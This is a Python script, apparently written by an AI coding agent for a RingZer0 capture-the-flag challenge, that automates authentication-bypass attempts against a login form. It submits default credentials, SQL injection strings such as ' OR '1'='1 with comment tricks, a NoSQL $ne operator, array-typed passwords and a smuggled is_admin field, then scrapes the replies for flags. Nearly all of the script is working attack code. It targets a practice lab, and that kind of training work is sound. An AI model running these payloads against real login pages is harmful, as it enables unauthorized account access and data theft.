#!/usr/bin/env python3
import http.cookiejar
import re
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10356/"


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.S | re.I)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.S | re.I)
    s = re.sub(r"<[^>]*>", " ", s)
    return re.sub(r"\s+", " ", s).strip()


def run_case(name, data, follow_id=True):
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    headers = {"User-Agent": "codex-ctf-login-probe/1.0"}
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE, data=body, headers={**headers, "Content-Type": "application/x-www-form-urlencoded"})
    with opener.open(req, timeout=15) as r:
        text = r.read().decode("utf-8", errors="replace")
    out = clean(text)
    flagish = re.findall(r"FLAG-[A-Za-z0-9_-]+|[A-Z0-9_]+\\{[^}]+\\}", out)
    print(f"\n=== {name} cookies={[c.name+'='+c.value for c in jar]} flagish={flagish}")
    print(out[:1800])
    if follow_id:
        req2 = urllib.request.Request(urllib.parse.urljoin(BASE, "/?id=1"), headers=headers)
        with opener.open(req2, timeout=15) as r:
            detail = r.read().decode("utf-8", errors="replace")
        dout = clean(detail)
        dflag = re.findall(r"FLAG-[A-Za-z0-9_-]+|[A-Z0-9_]+\\{[^}]+\\}", dout)
        print(f"--- after-login id=1 flagish={dflag}")
        print(dout[:1400])


def main():
    cases = [
        ("blank", {"login": "login", "user##login": "", "user##password": ""}),
        ("admin_admin", {"login": "login", "user##login": "Administrator", "user##password": "admin"}),
        ("admin_blank", {"login": "login", "user##login": "Administrator", "user##password": ""}),
        ("sql_or_both", {"login": "login", "user##login": "' OR '1'='1", "user##password": "' OR '1'='1"}),
        ("sql_admin_comment", {"login": "login", "user##login": "Administrator' -- ", "user##password": "x"}),
        ("sql_admin_or_comment", {"login": "login", "user##login": "Administrator' OR '1'='1' -- ", "user##password": "x"}),
        ("nosql_ne_literal", {"login": "login", "user##login": "Administrator", "user##password[$ne]": "x"}),
        ("array_password", {"login": "login", "user##login": "Administrator", "user##password[]": "x"}),
        ("field_smuggle_isadmin", {"login": "login", "user##login": "Administrator", "user##password": "x", "user##is_admin": "1"}),
        ("id1_plus_login", {"login": "login", "id": "1", "user##login": "Administrator", "user##password": "x"}),
    ]
    for name, data in cases:
        try:
            run_case(name, data)
        except Exception as e:
            print(f"\n=== {name} ERROR {e}")


if __name__ == "__main__":
    main()
